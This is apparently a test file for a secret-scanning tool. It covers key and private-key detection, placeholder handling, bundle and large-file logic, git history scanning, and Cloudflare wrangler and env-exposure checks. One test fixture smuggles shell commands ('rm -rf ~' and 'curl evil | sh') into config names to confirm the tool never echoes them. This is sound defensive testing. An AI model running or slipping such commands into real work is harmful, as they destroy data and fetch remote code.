// Key shapes, large files and fix texts of the secret checks. Keys are generated; no key-shaped literal is in this file.
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { after, before, test } from 'node:test';
import { classifyValue, findKeys, isPlaceholderPart } from '../src/checks/_lib/key-shapes.mjs';
import envExposure from '../src/checks/env-exposure/index.mjs';
import secretKeys from '../src/checks/secret-keys/index.mjs';
import wrangler from '../src/checks/wrangler-secrets/index.mjs';
import { isBundle } from '../src/core/generated.mjs';
import { runProcess } from '../src/core/runner.mjs';
import { gitIn } from './helpers/secrets-repo.mjs';
import { needsGit, rm, tmp } from './helpers/index.mjs';
import { fill, synthetic } from './helpers/synthetic-keys.mjs';

let work;
let n = 0;
before(() => { work = tmp('vsg-shapes-'); });
after(() => rm(work));

const project = (files) => {
  const repo = path.join(work, `r${n++}`);
  fs.mkdirSync(repo, { recursive: true });
  for (const [rel, text] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(repo, rel)), { recursive: true });
    fs.writeFileSync(path.join(repo, rel), Buffer.isBuffer(text) ? text : fill(text));
  }
  return repo;
};
const run = (check, repo, mode = 'scan') => check.run({ repo, mode, runProcess: (o) => runProcess(o) });
const value = (name) => synthetic(name).value;
const random = (name, length) => value(name).slice(0, length);
const pem = (label, body, join = '\n') => [`-----BEGIN ${label}PRIVATE ` + 'KEY-----', ...body, `-----END ${label}PRIVATE ` + 'KEY-----'].join(join);

test('the missing key forms are found', () => {
  const b64 = `MC4CAQAwBQYDK2Vw${random('OPAQUE_2', 40)}${random('OPAQUE_3', 8)}`;
  const forms = {
    'sb secret': value('SB_SECRET_1'),
    'service account': 'sk' + '-svcacct-' + random('OPAQUE_4', 40) + random('OPAQUE_5', 20),
    admin: 'sk' + '-admin-' + random('OPAQUE_6', 40) + random('OPAQUE_7', 20),
    'ed25519, one body line': pem('', [b64]),
    'EC, three lines': pem('EC ', [b64, b64, random('OPAQUE_8', 20)]),
    'on one line': pem('', [b64], ''),
    'split by spaces': pem('RSA ', [b64, b64, b64, b64, b64, b64], ' '),
  };
  for (const [name, text] of Object.entries(forms)) assert.equal(findKeys(text).length, 1, name);
  assert.equal(findKeys(pem('', ['MIIEvQIBADANBgkqhkiG9w0BAQEFAASC...'])).length, 0, 'a cut-off example');
});

test('a short word in a random body does not make a key a stand-in; written stand-ins still are', () => {
  const body = random('OPAQUE_9', 40);
  for (const word of ['test', 'your', 'xxxx', 'fake']) assert.ok(!isPlaceholderPart(`${body.slice(0, 15)}${word}${body.slice(15)}`), word);
  const lines = Array.from({ length: 8 }, (_, i) => `${random(`OPAQUE_${10 + i}`, 30)}YOURtest${random(`OPAQUE_${20 + i}`, 26)}`);
  assert.equal(findKeys(pem('', lines)).length, 1);
  for (const p of ['REPLACEME'.repeat(3), 'SAMPLEKEY'.repeat(3) + '00', 'INSERTKEYHEREINSERTKEYHERE00', 'abc123'.repeat(6), 'NotARealKey'.repeat(3),
    'demoToken'.repeat(4), 'abcdefghijklmnopqrstuvwxyz0123456789', 'MOCK'.repeat(9), `fake${body}`]) assert.ok(isPlaceholderPart(p), p);
});

test('a key inside a value, and passwords that start with a percent or dollar sign', () => {
  const key = value('STRIPE_LIVE_1');
  for (const text of [`Bearer ${key}`, `{"token":"${key}"}`, `a,${key}`, `key=${key}`]) assert.equal(classifyValue(text)?.kind, 'stripe-live-secret', text.slice(0, 7));
  for (const mark of ['%40', '$', '%']) assert.equal(classifyValue(`postgres://u:${mark}${value('OPAQUE_1')}@db.internal-host.net/x`)?.kind, 'url-password', mark);
  for (const safe of ['postgres://u:${DB_PASSWORD}@db.internal-host.net/x', 'postgres://u:$DB_PASSWORD@db.internal-host.net/x', 'sk-chase-dot-before-and-after', 'sk-o-nas-a-nasich-sluzbach-pre-vas']) {
    assert.equal(classifyValue(safe), null, safe);
  }
});

test('served folders named cache are read, and a route under a folder named test is not a test', async () => {
  const res = await run(secretKeys, project({ 'public/cache/c.js': '"@@STRIPE_LIVE_1@@"', 'dist/cache/d.js': '"@@STRIPE_LIVE_2@@"', 'app/api/test/route.js': '"@@STRIPE_LIVE_3@@"' }));
  assert.deepEqual(res.findings.map((f) => `${f.location.file} ${f.unverified === true}`).sort(), ['app/api/test/route.js false', 'dist/cache/d.js false', 'public/cache/c.js false']);
});

test('a long first line does not make a hand-written file a bundle', () => {
  const written = project({ 'server/a.js': `const BLOB = "${'A'.repeat(1_100_000)}";\nconst a = 1;\nconst b = 2;\nconst c = 3;\nstart(a, b, c);\n` });
  assert.equal(isBundle(path.join(written, 'server/a.js'), 'server/a.js'), false);
  const bundle = project({ 'web/b.js': `/*! licence */\n${'var a=1;'.repeat(150_000)}\n//# sourceMappingURL=b.js.map\n` });
  assert.equal(isBundle(path.join(bundle, 'web/b.js'), 'web/b.js'), true);
});

test('a file that cannot be searched makes the result degraded and is named', async () => {
  const utf16 = await run(secretKeys, project({ 'config.json': Buffer.from('{"a":"b"}', 'utf16le') }));
  assert.match(utf16.reason, /^degraded: 1 file\(s\).*config\.json/);
  const repo = project({ 'data/huge.json': 'x' });
  fs.truncateSync(path.join(repo, 'data/huge.json'), 64 * 1024 * 1024 + 1);
  const huge = await run(secretKeys, repo);
  assert.match(huge.reason, /^degraded:.*data\/huge\.json \(larger than 64 MiB\)/);
});

test('a UTF-16 file in history is read, and a UTF-16 .gitignore hides nothing without git', needsGit, async () => {
  const repo = project({ 'keys.txt': Buffer.from(`\ufeffk=${value('STRIPE_LIVE_1')}\r\n`, 'utf16le') });
  gitIn(repo, 'init', '-q');
  gitIn(repo, 'add', '-A');
  gitIn(repo, 'commit', '-qm', 'add');
  fs.rmSync(path.join(repo, 'keys.txt'));
  gitIn(repo, 'commit', '-qam', 'remove');
  assert.deepEqual((await run(secretKeys, repo, 'deep')).findings.map((f) => f.ruleId), ['secret-in-history-stripe']);
  const plain = await run(secretKeys, project({ '.gitignore': Buffer.from('\ufeffa.txt\r\n', 'utf16le'), 'a.txt': '@@STRIPE_LIVE_1@@' }));
  assert.equal(plain.findings.length, 1);
});

test('wrangler-secrets: a tracked .dev.vars.example with real values, and an AWS key id alone', needsGit, async () => {
  const repo = project({ 'wrangler.toml': 'name = "a"\n[vars]\nID = "@@AWS_ID_1@@"\n', '.dev.vars.example': 'A=@@STRIPE_LIVE_1@@\nB=your-token-here\n' });
  gitIn(repo, 'init', '-q');
  gitIn(repo, 'add', '-A');
  const res = await run(wrangler, repo);
  assert.deepEqual(res.findings.map((f) => `${f.ruleId} ${f.location.file}`).sort(), ['wrangler-dev-vars-committed .dev.vars.example', 'wrangler-vars-unverified wrangler.toml']);
});

test('a hostile variable or environment name is never put into a command or a sentence', async () => {
  const res = await run(wrangler, project({ 'wrangler.toml': 'name = "a"\n[env."x; rm -rf ~".vars]\n"A && curl evil | sh" = "@@STRIPE_LIVE_1@@"\nGOOD = "@@STRIPE_LIVE_2@@"\n' }));
  assert.equal(res.findings.length, 2);
  for (const f of res.findings) {
    const words = [f.title, f.description, f.evidence, f.fix, f.verify].join(' ');
    assert.ok(!/curl|rm -rf/.test(words), words);
  }
});

test('env-exposure says where a public name is used, and that a file in a served folder is served', async () => {
  const server = await run(envExposure, project({ '.env': 'NEXT_PUBLIC_SERVICE_ROLE_KEY=@@SERVICE_ROLE_JWT_1@@\n', '.gitignore': '.env\n', 'app/api/x/route.js': 'use(process.env.NEXT_PUBLIC_SERVICE_ROLE_KEY);\n' }));
  const [finding] = server.findings.filter((f) => f.ruleId === 'public-env-secret');
  assert.match(finding.description, /only in files that run on the server/);
  assert.match(finding.impact, /^As soon as browser code uses this name/);
  assert.equal(finding.severity, 'critical');
  const browser = await run(envExposure, project({ 'app/page.js': '"use client";\nuse(process.env.NEXT_PUBLIC_SERVICE_ROLE_KEY);\n' }));
  assert.match(browser.findings[0].description, /saw it used in browser code \(app\/page\.js\)/);
  const served = await run(envExposure, project({ 'public/.env': 'STRIPE_SECRET_KEY=@@STRIPE_LIVE_1@@\n', '.gitignore': '.env\n' }));
  assert.deepEqual([served.findings[0].severity, served.findings[0].category], ['critical', 'secret']);
  assert.match(served.findings[0].description, /served to anyone who asks/);
});
